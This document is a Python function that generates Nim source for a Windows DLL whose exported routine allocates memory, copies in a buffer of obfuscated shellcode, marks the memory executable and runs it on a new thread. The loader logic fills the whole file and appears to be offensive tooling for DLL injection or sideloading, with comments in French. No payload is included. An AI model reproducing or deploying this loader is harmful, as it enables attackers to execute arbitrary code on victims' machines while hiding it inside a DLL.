def inject_dll(func_name ):
    return"""
proc NimMain() {.cdecl, importc.}

""" + f"""proc {func_name}()""" + """{.stdcall, exportc, dynlib.}=
  let processId = GetCurrentProcessId()
  echo "Current process ID: ", processId
  
  # Allouer mémoire
  var allocated: LPVOID = VirtualAlloc(nil, shellcode.len, MEM_COMMIT, PAGE_READWRITE)
  # Copier le shellcode obfusqué
  copyMem(allocated, unsafeAddr shellcode[0], shellcode.len)
  
  var oldProtect: DWORD

  discard VirtualProtect(allocated , cast[SIZE_T](shellcode.len), 
                         PAGE_EXECUTE_READ, addr oldProtect)
  
  var threadId: DWORD
  let thread = CreateThread(
    nil,
    0,
    cast[LPTHREAD_START_ROUTINE](allocated),
    nil,
    0,
    addr threadId
  )

  if thread == 0:
    echo "Thread creation failed"
    discard VirtualFree(allocated, 0, MEM_RELEASE)
    return
  
  echo "Thread created with ID: ", threadId
  discard WaitForSingleObject(thread, INFINITE)
  discard CloseHandle(thread)
  
  # Nettoyer
  discard VirtualFree(allocated, 0, MEM_RELEASE)


proc DllMain(hinstDLL: HINSTANCE, fdwReason: DWORD, lpvReserved: LPVOID): BOOL {.stdcall, exportc, dynlib.} =
  if fdwReason == DLL_PROCESS_ATTACH:
    NimMain()
  
  return true
"""